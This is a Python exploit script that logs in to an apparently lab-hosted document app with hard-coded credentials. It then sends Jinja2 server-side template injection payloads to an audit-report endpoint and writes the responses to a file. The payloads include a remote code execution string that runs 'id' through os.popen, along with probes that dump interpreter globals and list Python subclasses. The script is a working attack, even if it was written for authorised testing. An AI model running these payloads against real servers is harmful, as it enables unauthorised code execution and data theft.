import json, urllib.request, traceback

BASE='https://21ef652b-0b43-4745-8a89-757408533160.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def req(method, path, body=None, token=None):
    h={'User-Agent':UA,'Content-Type':'application/json'}
    if token: h['Authorization']='Bearer '+token
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:3000]
    except Exception as e:
        return -1, 'ERR '+repr(e)
try:
    s,b=req('POST','/api/auth/login',{'email':'alice@vaultsync.io','password':'Password123!'})
    token=json.loads(b)['token']
    s,b=req('GET','/api/documents',token=token)
    docs=json.loads(b)['documents']
    docid=docs[0]['id']
    log('DOCID', docid)
    payloads = {
      'SANITY': '{{7*7}}',
      'LIPSUM_GLOBALS': '{{ lipsum.__globals__ }}',
      'CYCLER_RCE': "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
      'SELF_GLOBALS': '{{ self.__init__.__globals__ }}',
      'SUBCLASSES': "{{ ().__class__.__mro__[1].__subclasses__() }}",
    }
    for name,tpl in payloads.items():
        s,b=req('POST','/api/audit/report',{'documentId':docid,'document_id':docid,'template':tpl,'output_format':'text','format':'text'},token=token)
        log('PAYLOAD '+name, str(s)+' '+b[:2000])
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('ce-ssti.txt','w').write('\n\n'.join(out))
